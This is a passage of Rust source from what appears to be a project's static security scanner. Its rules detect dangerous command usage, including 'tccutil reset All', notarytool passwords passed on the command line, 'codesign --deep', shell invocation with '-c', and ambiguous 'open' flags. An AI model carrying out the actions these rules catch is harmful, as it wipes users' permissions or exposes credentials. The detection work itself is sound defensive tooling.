    }
    if let Some(&(line, _)) = string_args
        .iter()
        .find(|(_, val)| val.eq_ignore_ascii_case("All"))
    {
        findings.push(SastFinding {
            rule_id: "sast.rust.macos-unsafe-tccutil",
            path: ctx.rel_path.to_path_buf(),
            line,
            message: "never invoke `/usr/bin/tccutil reset All` (wipes every app's TCC permissions; TDD.md §7.3.5)".to_owned(),
        });
        return;
    }
    let has_reset = string_args.first().is_some_and(|(_, v)| *v == "reset");
    let has_accessibility = string_args
        .get(1)
        .is_some_and(|(_, v)| *v == "Accessibility");
    if !has_reset || !has_accessibility || arg_count < 3 {
        findings.push(SastFinding {
            rule_id: "sast.rust.macos-unsafe-tccutil",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: "`/usr/bin/tccutil` must strictly pass `[\"reset\", \"Accessibility\", <allowlisted_bundle_id>]` (3 args; TDD.md §7.3.5)".to_owned(),
        });
    }
}

fn find_enclosing_command_new_ident(ctx: &RustScanCtx<'_>, lit_idx: usize) -> Option<usize> {
    // Walk back at most 12 tokens within the same expression to handle both
    // `Command::new("/usr/bin/tccutil")` and `Command::new(Path::new("/usr/bin/tccutil"))`.
    let start = lit_idx.saturating_sub(12);
    for pos in (start..lit_idx).rev() {
        if ctx.tokens[pos].text == ";" || ctx.tokens[pos].text == "{" || ctx.tokens[pos].text == "}"
        {
            break;
        }
        if ctx.tokens[pos].kind == TokenKind::Ident
            && ctx.command_aliases.contains(&ctx.tokens[pos].text)
            && ctx.tokens.get(pos + 1).is_some_and(|t| t.text == "::")
            && ctx
                .tokens
                .get(pos + 2)
                .is_some_and(|t| t.kind == TokenKind::Ident && t.text == "new")
            && ctx.tokens.get(pos + 3).is_some_and(|t| t.text == "(")
            && let Some(close) = find_matching_delim(ctx.tokens, pos + 4, "(", ")")
            && lit_idx < close
        {
            return Some(pos);
        }
    }
    None
}

fn collect_command_args_for_literal<'a>(
    ctx: &'a RustScanCtx<'_>,
    idx: usize,
) -> (bool, usize, Vec<(usize, &'a str)>) {
    let mut arg_count = 0usize;
    let mut string_args: Vec<(usize, &'a str)> = Vec::new();
    let mut cur = idx + 1;
    let mut in_arg_call = false;

    let stmt_start = cur;
    while let Some(t) = ctx.tokens.get(cur) {
        if t.text == ";" || t.text == "}" {
            cur += 1;
            break;
        }
        if let Some(next_cur) =
            try_consume_arg_call(ctx.tokens, cur, &mut arg_count, &mut string_args)
        {
            in_arg_call = true;
            cur = next_cur;
            continue;
        }
        cur += 1;
    }
    let stmt_end = cur;

    // Also support wrapper helpers like `run_cmd("/usr/bin/tccutil", &["reset", "All"])` where
    // args are passed as a sibling array/vec slice argument rather than `.arg(...)`/`.args(...)`.
    if !in_arg_call && stmt_start < stmt_end {
        let stmt_slice = &ctx.tokens[stmt_start..stmt_end];
        if stmt_slice.iter().any(|t| t.text == "[") {
            collect_command_arg_elements(stmt_slice, true, &mut arg_count, &mut string_args);
            if arg_count > 0 {
                in_arg_call = true;
            }
        }
    }

    if let Some(cmd_ident_idx) = find_enclosing_command_new_ident(ctx, idx)
        && let Some(var_name) = find_assigned_command_var(ctx, cmd_ident_idx)
    {
        let mut brace_depth: i32 = 0;
        while let Some(t) = ctx.tokens.get(cur) {
            if t.kind == TokenKind::Punct {
                if t.text == "{" {
                    brace_depth += 1;
                } else if t.text == "}" {
                    brace_depth -= 1;
                    if brace_depth < 0 {
                        break;
                    }
                }
            }
            if t.kind == TokenKind::Ident && t.text == var_name {
                let mut chain_cur = cur + 1;
                let mut consumed_any = false;
                // Consume chained `.arg(...).arg(...).args(...)` calls on `var_name` (`#5`).
                while let Some(next_cur) =
                    try_consume_arg_call(ctx.tokens, chain_cur, &mut arg_count, &mut string_args)
                {
                    in_arg_call = true;
                    consumed_any = true;
                    chain_cur = next_cur;
                }
                if consumed_any {
                    cur = chain_cur;
                    continue;
                }
            }
            cur += 1;
        }
    }

    (in_arg_call, arg_count, string_args)
}

fn try_consume_arg_call<'a>(
    tokens: &'a [Token],
    dot_idx: usize,
    arg_count: &mut usize,
    string_args: &mut Vec<(usize, &'a str)>,
) -> Option<usize> {
    if tokens.get(dot_idx).is_none_or(|t| t.text != ".") {
        return None;
    }
    let method = tokens.get(dot_idx + 1)?;
    if method.kind != TokenKind::Ident || !matches!(method.text.as_str(), "arg" | "args") {
        return None;
    }
    if tokens.get(dot_idx + 2).is_none_or(|t| t.text != "(") {
        return None;
    }
    let end = find_matching_delim(tokens, dot_idx + 3, "(", ")")?;
    collect_command_arg_elements(
        &tokens[dot_idx + 3..end],
        method.text == "args",
        arg_count,
        string_args,
    );
    Some(end + 1)
}

fn collect_command_arg_elements<'a>(
    slice: &'a [Token],
    is_plural: bool,
    arg_count: &mut usize,
    string_args: &mut Vec<(usize, &'a str)>,
) {
    if !is_plural {
        *arg_count += 1;
        if let Some(first) = slice.iter().find(|t| t.kind == TokenKind::StringLit) {
            string_args.push((first.line, first.text.as_str()));
        }
        return;
    }
    // Count comma-separated elements inside `[...]` if present; otherwise treat as 1 iterable arg.
    let Some(open_bracket) = slice.iter().position(|t| t.text == "[") else {
        *arg_count += 1;
        for t in slice {
            if t.kind == TokenKind::StringLit {
                string_args.push((t.line, t.text.as_str()));
            }
        }
        return;
    };
    let Some(close_bracket) = find_matching_delim(slice, open_bracket + 1, "[", "]") else {
        return;
    };
    let inner = &slice[open_bracket + 1..close_bracket];
    if inner.is_empty() {
        return;
    }
    let mut depth = 0usize;
    let mut elem_has_tokens = false;
    for t in inner {
        if t.kind == TokenKind::Punct {
            match t.text.as_str() {
                "(" | "[" | "{" => depth += 1,
                ")" | "]" | "}" => depth = depth.saturating_sub(1),
                "," if depth == 0 => {
                    if elem_has_tokens {
                        *arg_count += 1;
                        elem_has_tokens = false;
                    }
                    continue;
                }
                _ => {}
            }
        }
        elem_has_tokens = true;
        if depth == 0 && t.kind == TokenKind::StringLit {
            string_args.push((t.line, t.text.as_str()));
        }
    }
    if elem_has_tokens {
        *arg_count += 1;
    }
}

fn is_forbidden_notary_arg(val: &str) -> bool {
    matches!(val, "--password" | "--apple-id" | "-p")
        || val.starts_with("--password=")
        || val.starts_with("--apple-id=")
}

fn check_macos_notary_password_rust(
    ctx: &RustScanCtx<'_>,
    idx: usize,
    tok: &Token,
    findings: &mut Vec<SastFinding>,
) {
    if tok.kind != TokenKind::StringLit
        || has_sast_allow(ctx.lines, tok.line, "macos-notary-password")
    {
        return;
    }

    // Case A: multi-statement `let mut c = Command::new("/usr/bin/xcrun"); c.arg("notarytool"); c.arg("--password");`
    if matches!(tok.text.as_str(), "xcrun" | "/usr/bin/xcrun") {
        let (_, _, string_args) = collect_command_args_for_literal(ctx, idx);
        if string_args.iter().any(|&(_, v)| v == "notarytool")
            && let Some(&(bad_line, bad_val)) = string_args
                .iter()
                .find(|&&(_, v)| is_forbidden_notary_arg(v))
        {
            findings.push(SastFinding {
                    rule_id: "sast.rust.macos-notary-password-cli",
                    path: ctx.rel_path.to_path_buf(),
                    line: bad_line,
                    message: format!(
                        "never pass `{bad_val}` to `notarytool` on the CLI (use `--keychain-profile <profile>`; TDD.md §11)"
                    ),
                });
        }
        return;
    }

    // Case B: single-statement `vec!["notarytool", ..., "--password=..."]` or `run_cmd(..., &["notarytool", ...])`
    // (skip when already enclosed directly inside `Command::new("xcrun")` to avoid duplicate reports).
    if tok.text != "notarytool" {
        return;
    }
    // Check if an earlier `"xcrun"` / `"/usr/bin/xcrun"` literal in the same statement already scanned it.
    let mut back = idx;
    while back > 0 {
        back -= 1;
        let prev = &ctx.tokens[back];
        if prev.text == ";" || prev.text == "{" || prev.text == "}" {
            break;
        }
        if prev.kind == TokenKind::StringLit
            && matches!(prev.text.as_str(), "xcrun" | "/usr/bin/xcrun")
        {
            return;
        }
    }

    let mut cur = idx + 1;
    while let Some(t) = ctx.tokens.get(cur) {
        if t.text == ";" || t.text == "}" {
            break;
        }
        if t.kind == TokenKind::StringLit && is_forbidden_notary_arg(&t.text) {
            findings.push(SastFinding {
                rule_id: "sast.rust.macos-notary-password-cli",
                path: ctx.rel_path.to_path_buf(),
                line: t.line,
                message: format!(
                    "never pass `{}` to `notarytool` on the CLI (use `--keychain-profile <profile>`; TDD.md §11)",
                    t.text
                ),
            });
            return;
        }
        cur += 1;
    }
}

fn check_objc_method_catch_unwind(
    ctx: &RustScanCtx<'_>,
    idx: usize,
    tok: &Token,
    findings: &mut Vec<SastFinding>,
) {
    // Match `#[unsafe(method(...))]` AND `#[unsafe(method_id(...))]` followed by optional visibility/unsafe + `fn` (`#5`).
    if tok.text != "#"
        || ctx.tokens.get(idx + 1).is_none_or(|t| t.text != "[")
        || !ctx
            .tokens
            .get(idx + 2)
            .is_some_and(|t| t.kind == TokenKind::Ident && t.text == "unsafe")
        || ctx.tokens.get(idx + 3).is_none_or(|t| t.text != "(")
        || !ctx.tokens.get(idx + 4).is_some_and(|t| {
            t.kind == TokenKind::Ident && matches!(t.text.as_str(), "method" | "method_id")
        })
    {
        return;
    }
    let Some(attr_end) = find_matching_delim(ctx.tokens, idx + 2, "[", "]") else {
        return;
    };
    let mut cursor = attr_end + 1;
    // Skip any stacked outer attributes `#[...]`.
    while ctx.tokens.get(cursor).is_some_and(|t| t.text == "#")
        && ctx.tokens.get(cursor + 1).is_some_and(|t| t.text == "[")
    {
        if let Some(next_end) = find_matching_delim(ctx.tokens, cursor + 2, "[", "]") {
            cursor = next_end + 1;
        } else {
            break;
        }
    }
    // Skip optional `pub` / `pub(...)` / `unsafe` before `fn`.
    if ctx
        .tokens
        .get(cursor)
        .is_some_and(|t| t.kind == TokenKind::Ident && t.text == "pub")
    {
        cursor += 1;
        if ctx.tokens.get(cursor).is_some_and(|t| t.text == "(")
            && let Some(p_end) = find_matching_delim(ctx.tokens, cursor + 1, "(", ")")
        {
            cursor = p_end + 1;
        }
    }
    if ctx
        .tokens
        .get(cursor)
        .is_some_and(|t| t.kind == TokenKind::Ident && t.text == "unsafe")
    {
        cursor += 1;
    }
    let Some(fn_tok) = ctx.tokens.get(cursor) else {
        return;
    };
    if fn_tok.kind != TokenKind::Ident || fn_tok.text != "fn" {
        return;
    }
    if has_sast_allow(ctx.lines, tok.line, "ffi-unwind")
        || has_sast_allow(ctx.lines, fn_tok.line, "ffi-unwind")
    {
        return;
    }
    if let Some(body_tokens) = find_fn_body_tokens(ctx.tokens, cursor + 2)
        && !body_invokes_catch_unwind(body_tokens)
    {
        findings.push(SastFinding {
                rule_id: "sast.rust.ffi-missing-catch-unwind",
                path: ctx.rel_path.to_path_buf(),
                line: fn_tok.line,
                message: "Objective-C `#[unsafe(method(...))]` callback must guard its body with `catch_unwind(...)` (AGENTS.md §5.1)".to_owned(),
            });
    }
}

fn check_macos_codesign_deep_rust(
    ctx: &RustScanCtx<'_>,
    idx: usize,
    tok: &Token,
    findings: &mut Vec<SastFinding>,
) {
    if tok.kind != TokenKind::StringLit
        || !matches!(tok.text.as_str(), "codesign" | "/usr/bin/codesign")
    {
        return;
    }
    // Scan the enclosing statement (chained `.arg(...)` / `run_cmd("/usr/bin/codesign", &[...])`)
    // plus any two-statement `let mut c = Command::new("codesign"); c.arg("--deep");` usage.
    let mut cur = idx + 1;
    while let Some(t) = ctx.tokens.get(cur) {
        if t.text == ";" || t.text == "}" {
            cur += 1;
            break;
        }
        if t.kind == TokenKind::StringLit && t.text == "--deep" {
            findings.push(SastFinding {
                rule_id: "sast.rust.macos-codesign-deep",
                path: ctx.rel_path.to_path_buf(),
                line: t.line,
                message: "never invoke `codesign --deep` (sign nested binaries strictly inside-out; AGENTS.md §4, TDD.md §11)".to_owned(),
            });
            return;
        }
        cur += 1;
    }

    if idx >= 4
        && ctx.tokens[idx - 1].text == "("
        && ctx.tokens[idx - 2].text == "new"
        && ctx.tokens[idx - 3].text == "::"
        && ctx.command_aliases.contains(&ctx.tokens[idx - 4].text)
        && let Some(var_name) = find_assigned_command_var(ctx, idx - 4)
    {
        let mut brace_depth: i32 = 0;
        while let Some(t) = ctx.tokens.get(cur) {
            if t.kind == TokenKind::Punct {
                if t.text == "{" {
                    brace_depth += 1;
                } else if t.text == "}" {
                    brace_depth -= 1;
                    if brace_depth < 0 {
                        break;
                    }
                }
            }
            if t.kind == TokenKind::Ident
                && t.text == var_name
                && ctx.tokens.get(cur + 1).is_some_and(|p| p.text == ".")
                && ctx.tokens.get(cur + 2).is_some_and(|m| {
                    m.kind == TokenKind::Ident && matches!(m.text.as_str(), "arg" | "args")
                })
            {
                let mut stmt = cur + 3;
                while let Some(st) = ctx.tokens.get(stmt) {
                    if st.text == ";" || st.text == "}" {
                        break;
                    }
                    if st.kind == TokenKind::StringLit && st.text == "--deep" {
                        findings.push(SastFinding {
                                rule_id: "sast.rust.macos-codesign-deep",
                                path: ctx.rel_path.to_path_buf(),
                                line: st.line,
                                message: "never invoke `codesign --deep` (sign nested binaries strictly inside-out; AGENTS.md §4, TDD.md §11)".to_owned(),
                            });
                        return;
                    }
                    stmt += 1;
                }
            }
            cur += 1;
        }
    }
}

fn is_forbidden_macos_open_flag(flag: &str) -> bool {
    if !flag.starts_with('-') || flag.starts_with("--") || flag.len() < 2 {
        return false;
    }
    let rest = &flag[1..];
    rest.bytes().all(|b| b.is_ascii_alphabetic()) && rest.bytes().any(|b| matches!(b, b'a' | b'b'))
}

fn find_assigned_command_var<'a>(
    ctx: &'a RustScanCtx<'_>,
    cmd_ident_idx: usize,
) -> Option<&'a str> {
    // Walk backward over optional `std::process::` prefix before `Command::new(...)`.
    let mut start = cmd_ident_idx;
    while start >= 2
        && ctx.tokens[start - 1].kind == TokenKind::Punct
        && ctx.tokens[start - 1].text == "::"
        && ctx.tokens[start - 2].kind == TokenKind::Ident
    {
        start -= 2;
    }
    if start < 2
        || ctx.tokens[start - 1].kind != TokenKind::Punct
        || ctx.tokens[start - 1].text != "="
    {
        return None;
    }
    let var_tok = &ctx.tokens[start - 2];
    if var_tok.kind != TokenKind::Ident {
        return None;
    }
    // Verify preceding `let` or `let mut`.
    let is_let_binding = (start >= 3
        && ctx.tokens[start - 3].kind == TokenKind::Ident
        && ctx.tokens[start - 3].text == "let")
        || (start >= 4
            && ctx.tokens[start - 3].kind == TokenKind::Ident
            && ctx.tokens[start - 3].text == "mut"
            && ctx.tokens[start - 4].kind == TokenKind::Ident
            && ctx.tokens[start - 4].text == "let");
    is_let_binding.then_some(var_tok.text.as_str())
}

fn check_macos_open_command(
    ctx: &RustScanCtx<'_>,
    arg_start: usize,
    line: usize,
    findings: &mut Vec<SastFinding>,
) {
    let Some(first_arg) = ctx.tokens.get(arg_start) else {
        return;
    };
    if first_arg.kind != TokenKind::StringLit {
        return;
    }
    if first_arg.text == "open" {
        findings.push(SastFinding {
            rule_id: "sast.rust.macos-unsafe-open",
            path: ctx.rel_path.to_path_buf(),
            line,
            message: "never invoke bare `Command::new(\"open\")` (PATH-hijackable; use absolute `/usr/bin/open` with exact bundle path; TDD.md §10.2)".to_owned(),
        });
        return;
    }
    if first_arg.text != "/usr/bin/open" {
        return;
    }

    // 1. Scan chained calls on the same statement up to `;` (stopping at `"--args"`).
    let mut cur = arg_start + 1;
    let mut saw_double_dash_args = false;
    while let Some(t) = ctx.tokens.get(cur) {
        if t.text == ";" {
            cur += 1;
            break;
        }
        if t.kind == TokenKind::StringLit {
            if t.text == "--args" {
                saw_double_dash_args = true;
            } else if !saw_double_dash_args && is_forbidden_macos_open_flag(&t.text) {
                findings.push(SastFinding {
                    rule_id: "sast.rust.macos-unsafe-open",
                    path: ctx.rel_path.to_path_buf(),
                    line: t.line,
                    message: format!(
                        "never pass `{}` (`-a`/`-b`) to `/usr/bin/open` (resolves ambiguous bundle; pass exact canonical bundle path; TDD.md §10.2)",
                        t.text
                    ),
                });
                return;
            }
        }
        cur += 1;
    }

    // 2. Track two-statement idiom (`let mut c = Command::new("/usr/bin/open"); c.args([...]);`)
    //    within the enclosing block scope (`H6`).
    let cmd_ident_idx = arg_start.saturating_sub(4);
    let Some(var_name) = find_assigned_command_var(ctx, cmd_ident_idx) else {
        return;
    };
    let mut brace_depth: i32 = 0;
    while let Some(t) = ctx.tokens.get(cur) {
        if t.kind == TokenKind::Punct {
            if t.text == "{" {
                brace_depth += 1;
            } else if t.text == "}" {
                brace_depth -= 1;
                if brace_depth < 0 {
                    break;
                }
            }
        }
        if t.kind == TokenKind::Ident
            && t.text == var_name
            && ctx.tokens.get(cur + 1).is_some_and(|p| p.text == ".")
            && ctx.tokens.get(cur + 2).is_some_and(|m| {
                m.kind == TokenKind::Ident && matches!(m.text.as_str(), "arg" | "args")
            })
        {
            let mut stmt = cur + 3;
            while let Some(st) = ctx.tokens.get(stmt) {
                if st.text == ";" || st.text == "}" {
                    break;
                }
                if st.kind == TokenKind::StringLit {
                    if st.text == "--args" {
                        saw_double_dash_args = true;
                    } else if !saw_double_dash_args && is_forbidden_macos_open_flag(&st.text) {
                        findings.push(SastFinding {
                            rule_id: "sast.rust.macos-unsafe-open",
                            path: ctx.rel_path.to_path_buf(),
                            line: st.line,
                            message: format!(
                                "never pass `{}` (`-a`/`-b`) to `/usr/bin/open` (resolves ambiguous bundle; pass exact canonical bundle path; TDD.md §10.2)",
                                st.text
                            ),
                        });
                        return;
                    }
                }
                stmt += 1;
            }
        }
        cur += 1;
    }
}

fn check_extern_fn_catch_unwind(
    ctx: &RustScanCtx<'_>,
    idx: usize,
    tok: &Token,
    findings: &mut Vec<SastFinding>,
) {
    if !ctx.is_prod_file || tok.kind != TokenKind::Ident || tok.text != "extern" {
        return;
    }
    let fn_idx = match ctx.tokens.get(idx + 1) {
        Some(next) if next.kind == TokenKind::Ident && next.text == "fn" => idx + 1,
        Some(next)
            if next.kind == TokenKind::StringLit
                && ctx
                    .tokens
                    .get(idx + 2)
                    .is_some_and(|t| t.kind == TokenKind::Ident && t.text == "fn") =>
        {
            idx + 2
        }
        _ => return,
    };

    // Distinguish definitions (`extern "C" fn name(...) { ... }`) from fn-pointer types (`extern "C" fn(...)`).
    if !ctx
        .tokens
        .get(fn_idx + 1)
        .is_some_and(|t| t.kind == TokenKind::Ident)
    {
        return;
    }

    if has_sast_allow(ctx.lines, tok.line, "ffi-unwind") {
        return;
    }

    if let Some(body_tokens) = find_fn_body_tokens(ctx.tokens, fn_idx + 2)
        && !body_invokes_catch_unwind(body_tokens)
    {
        findings.push(SastFinding {
                rule_id: "sast.rust.ffi-missing-catch-unwind",
                path: ctx.rel_path.to_path_buf(),
                line: tok.line,
                message: "`extern` callback must guard its body with a `catch_unwind(...)` call (AGENTS.md §5.1)".to_owned(),
            });
    }
}

fn collect_command_aliases(tokens: &[Token]) -> BTreeSet<String> {
    collect_type_aliases(tokens, "Command")
}

fn collect_type_aliases(tokens: &[Token], type_name: &str) -> BTreeSet<String> {
    let mut aliases = BTreeSet::new();
    aliases.insert(type_name.to_owned());
    let mut idx = 0usize;
    while idx + 2 < tokens.len() {
        if tokens[idx].kind == TokenKind::Ident
            && tokens[idx].text == type_name
            && tokens[idx + 1].kind == TokenKind::Ident
            && tokens[idx + 1].text == "as"
            && tokens[idx + 2].kind == TokenKind::Ident
        {
            aliases.insert(tokens[idx + 2].text.clone());
        }
        idx += 1;
    }
    aliases
}

fn call_args_contain_ident(tokens: &[Token], open_paren_idx: usize, needle: &str) -> bool {
    let mut depth = 0usize;
    for tok in &tokens[open_paren_idx..] {
        match tok.text.as_str() {
            "(" => depth += 1,
            ")" => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    return false;
                }
            }
            text if tok.kind == TokenKind::Ident && text == needle => return true,
            _ => {}
        }
    }
    false
}

fn is_suspicious_shell_command(tokens: &[Token], arg_start_idx: usize) -> bool {
    let Some(close_paren) = find_matching_delim(tokens, arg_start_idx, "(", ")") else {
        return false;
    };
    let arg_tokens = &tokens[arg_start_idx..close_paren];
    if arg_tokens.is_empty() {
        return false;
    }

    // Check literal shell binary as first argument: `Command::new("sh")` / `Command::new("/bin/bash")`.
    if let Some(first_str) = arg_tokens.iter().find(|t| t.kind == TokenKind::StringLit) {
        if is_shell_binary_literal(&first_str.text) {
            return true;
        }
        // Known non-shell literal (e.g., `Command::new("git").arg("sh")`) -> safe.
        if arg_tokens.len() == 1 {
            return false;
        }
    }

    // Non-literal binary (e.g., `Command::new(shell)`): flag if the same statement chains `.arg("-c")` / `.args(["-c", ...])`.
    let mut cursor = close_paren + 1;
    while cursor < tokens.len() && tokens[cursor].text != ";" && tokens[cursor].text != "}" {
        if tokens[cursor].text == "."
            && tokens.get(cursor + 1).is_some_and(|t| {
                t.kind == TokenKind::Ident && matches!(t.text.as_str(), "arg" | "args")
            })
            && tokens.get(cursor + 2).is_some_and(|t| t.text == "(")
            && let Some(arg_end) = find_matching_delim(tokens, cursor + 3, "(", ")")
        {
            for tok in &tokens[cursor + 3..arg_end] {
                if tok.kind == TokenKind::StringLit {
                    let lower = tok.text.to_ascii_lowercase();
                    if SHELL_EXEC_FLAGS.contains(&lower.as_str()) {
                        return true;
                    }
                }
            }
            cursor = arg_end + 1;
            continue;
        }
        cursor += 1;
    }

    false
}

fn is_shell_binary_literal(raw: &str) -> bool {
    let basename = raw
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(raw)
        .to_ascii_lowercase();
    SHELL_BASENAMES.contains(&basename.as_str())
}

fn find_matching_delim(
    tokens: &[Token],
    after_open_idx: usize,
    open: &str,
    close: &str,
) -> Option<usize> {
    let mut depth = 1usize;
    let mut cursor = after_open_idx;
    while cursor < tokens.len() {
        if tokens[cursor].kind == TokenKind::Punct {
            if tokens[cursor].text == open {
                depth += 1;
            } else if tokens[cursor].text == close {
                depth -= 1;
                if depth == 0 {
                    return Some(cursor);
                }
            }
        }
        cursor += 1;
    }
    None
}

fn parse_rust_int_literal(raw: &str) -> Option<u64> {
    let cleaned = raw.replace('_', "");
    let mut core = cleaned.as_str();
    for suffix in [
        "u8", "u16", "u32", "u64", "u128", "usize", "i8", "i16", "i32", "i64", "i128", "isize",
    ] {
        if let Some(stripped) = core.strip_suffix(suffix) {
            core = stripped;
            break;
        }
    }
    if let Some(hex) = core.strip_prefix("0x").or_else(|| core.strip_prefix("0X")) {
        u64::from_str_radix(hex, 16).ok()
    } else if let Some(bin) = core.strip_prefix("0b").or_else(|| core.strip_prefix("0B")) {
        u64::from_str_radix(bin, 2).ok()
    } else if let Some(oct) = core.strip_prefix("0o").or_else(|| core.strip_prefix("0O")) {
        u64::from_str_radix(oct, 8).ok()
    } else {
        core.parse::<u64>().ok()
    }
}

fn collect_cfg_test_token_ranges(tokens: &[Token]) -> Vec<(usize, usize)> {
    let mut ranges = Vec::new();
    let mut idx = 0usize;
    while idx + 6 < tokens.len() {
        if tokens[idx].text == "#"
            && tokens[idx + 1].text == "["
            && tokens[idx + 2].kind == TokenKind::Ident
            && tokens[idx + 2].text == "cfg"
            && tokens[idx + 3].text == "("
            && tokens[idx + 4].kind == TokenKind::Ident
            && tokens[idx + 4].text == "test"
            && tokens[idx + 5].text == ")"
            && tokens[idx + 6].text == "]"
        {
            let mut cursor = idx + 7;
            // Skip stacked outer attributes `#[...]`
            while cursor + 1 < tokens.len()
                && tokens[cursor].text == "#"
                && tokens[cursor + 1].text == "["
            {
                if let Some(attr_end) = find_matching_delim(tokens, cursor + 2, "[", "]") {
                    cursor = attr_end + 1;
                } else {
                    break;
                }
            }
            // Scan forward to item's `{` without crossing a top-level `;` (external `mod tests;`!).
            let mut paren = 0usize;
            let mut bracket = 0usize;
            while cursor < tokens.len() {
                if tokens[cursor].kind == TokenKind::Punct {
                    match tokens[cursor].text.as_str() {
                        "(" => paren += 1,
                        ")" => paren = paren.saturating_sub(1),
                        "[" => bracket += 1,
                        "]" => bracket = bracket.saturating_sub(1),
                        ";" if paren == 0 && bracket == 0 => break,
                        "{" if paren == 0 && bracket == 0 => {
                            if let Some(close_brace) =
                                find_matching_delim(tokens, cursor + 1, "{", "}")
                            {
                                ranges.push((cursor, close_brace));
                                idx = close_brace;
                            }
                            break;
                        }
                        _ => {}
                    }
                }
                cursor += 1;
            }
        }
        idx += 1;
    }
    ranges
}

fn find_fn_body_tokens(tokens: &[Token], start_idx: usize) -> Option<&[Token]> {
    let mut idx = start_idx;
    let mut paren = 0usize;
    let mut bracket = 0usize;
    let mut angle = 0usize;
    let mut saw_param_list_close = false;

    while idx < tokens.len() {
        if tokens[idx].kind == TokenKind::Punct {
            match tokens[idx].text.as_str() {
                "(" => paren += 1,
                ")" => {
                    paren = paren.saturating_sub(1);
                    if paren == 0 && bracket == 0 && angle == 0 {
                        saw_param_list_close = true;
                    }
                }
                "[" => bracket += 1,
                "]" => bracket = bracket.saturating_sub(1),
                "<" if paren == 0 && bracket == 0 => angle += 1,
                ">" if paren == 0 && bracket == 0 => angle = angle.saturating_sub(1),
                ";" if paren == 0 && bracket == 0 && angle == 0 => return None,
                "{" => {
                    let close = find_matching_delim(tokens, idx + 1, "{", "}")?;
                    if saw_param_list_close && paren == 0 && bracket == 0 && angle == 0 {
                        return Some(&tokens[idx + 1..close]);
                    }
                    // Skip const-generic `{ ... }` expression inside signature
                    idx = close + 1;
                    continue;
                }
                _ => {}
            }
        }
        idx += 1;
    }
    None
}

fn body_invokes_catch_unwind(body_tokens: &[Token]) -> bool {
    for (idx, tok) in body_tokens.iter().enumerate() {
        if tok.kind != TokenKind::Ident || tok.text != "catch_unwind" {
            continue;
        }
        let Some(next) = body_tokens.get(idx + 1) else {
            continue;
        };
        if next.kind == TokenKind::Punct && next.text == "(" {
            return true;
        }
        // Turbofish call: `catch_unwind::<_, _>(...)`
        if next.kind == TokenKind::Punct
            && next.text == "::"
            && body_tokens.get(idx + 2).is_some_and(|t| t.text == "<")
            && let Some(gt_idx) = find_matching_delim(body_tokens, idx + 3, "<", ">")
            && body_tokens.get(gt_idx + 1).is_some_and(|t| t.text == "(")
        {
            return true;
        }
    }
    false
}

fn has_sast_allow(lines: &[&str], one_based_line: usize, rule_tag: &str) -> bool {
    if one_based_line == 0 || one_based_line > lines.len() {
        return false;
    }
    let marker = format!("SAST-ALLOW({rule_tag}):");
    let mut cursor = one_based_line - 1;
    let mut in_multiline_attr = false;
    let mut attr_bracket_balance: i32 = 0;

    while cursor > 0 {
        cursor -= 1;
        let trimmed = lines[cursor].trim();

        if in_multiline_attr {
            attr_bracket_balance += count_brackets_outside_strings(trimmed);
            if trimmed.starts_with("#[") && attr_bracket_balance >= 0 {
                in_multiline_attr = false;
                attr_bracket_balance = 0;
            }
            continue;
        }

        // Skip doc comments `///` (cannot hold `SAST-ALLOW` directives), check normal `//` comments.
        if trimmed.starts_with("///") {
            continue;
        }
        if let Some(comment) = trimmed.strip_prefix("//") {
            if let Some((_, reason)) = comment.split_once(&marker)
                && !reason.trim().is_empty()
            {
                return true;
            }
            continue;
        }
        if trimmed.starts_with("#[") {
            continue;
        }
        if trimmed.ends_with(']') {
            let balance = count_brackets_outside_strings(trimmed);
            if balance < 0 {
                in_multiline_attr = true;
                attr_bracket_balance = balance;
                continue;
            }
        }
        break;
    }
    false
}

fn scan_workspace_bridges(workspace_root: &Path) -> Vec<SastFinding> {
    let bridges_dir = workspace_root.join("bridges");
    if !bridges_dir.is_dir() {
        return Vec::new();
    }
    let mut files = Vec::new();
    collect_files_by_ext(&bridges_dir, &["js", "mjs", "qml", "json"], &mut files);
    files.sort();

    let mut findings = Vec::new();
    for file in files {
        let Ok(content) = fs::read_to_string(&file) else {
            continue;
        };
        let rel = file
            .strip_prefix(workspace_root)
            .unwrap_or(&file)
            .to_path_buf();
        findings.extend(scan_bridge_source(&rel, &content));
    }
    findings
}

fn has_ext(path: &Path, expected: &str) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .is_some_and(|ext| ext.eq_ignore_ascii_case(expected))
}

pub fn scan_bridge_source(rel_path: &Path, content: &str) -> Vec<SastFinding> {
    let rel_str = rel_path.to_string_lossy().replace('\\', "/");
    let mut findings = Vec::new();

    if rel_str.ends_with("bridges/gnome-shell/metadata.json") {
        findings.extend(scan_gnome_metadata_json(rel_path, content));
        return findings;
    }
    if rel_str.ends_with("bridges/kwin-plasma6/metadata.json") {
        findings.extend(scan_kwin_metadata_json(rel_path, content));
        return findings;
    }

    let is_js = has_ext(rel_path, "js") || has_ext(rel_path, "mjs");
    let is_qml = has_ext(rel_path, "qml");
    if !is_js && !is_qml {
        return findings;
    }

    let tokens = tokenize_js_like(content);
    let is_gnome = rel_str.contains("bridges/gnome-shell/") && is_js;
    let is_kwin = rel_str.contains("bridges/kwin-plasma6/") && is_qml;

    for (idx, tok) in tokens.iter().enumerate() {
        check_js_token_rules(
            rel_path,
            &tokens,
            idx,
            tok,
            is_gnome,
            is_kwin,
            &mut findings,
        );
    }

    findings
}

fn scan_gnome_metadata_json(rel_path: &Path, content: &str) -> Vec<SastFinding> {
    let mut findings = Vec::new();
    match serde_json::from_str::<serde_json::Value>(content) {
        Ok(val) => {
            if let Some(modes) = val
                .get("session-modes")
                .and_then(serde_json::Value::as_array)
            {
                for mode in modes {
                    if mode.as_str() == Some("unlock-dialog") {
                        findings.push(SastFinding {
                            rule_id: "sast.bridge.gnome-unlock-dialog",
                            path: rel_path.to_path_buf(),
                            line: 1,
                            message: "never declare `unlock-dialog` session-mode in GNOME metadata.json (EGO rejection; AGENTS.md §4)".to_owned(),
                        });
                    }
                }
            }
        }
        Err(_) => {
            if content.contains("unlock-dialog") {
                findings.push(SastFinding {
                    rule_id: "sast.bridge.gnome-unlock-dialog",
                    path: rel_path.to_path_buf(),
                    line: 1,
                    message: "never declare `unlock-dialog` session-mode in GNOME metadata.json (EGO rejection; AGENTS.md §4)".to_owned(),
                });
            }
        }
    }
    findings
}

fn scan_kwin_metadata_json(rel_path: &Path, content: &str) -> Vec<SastFinding> {
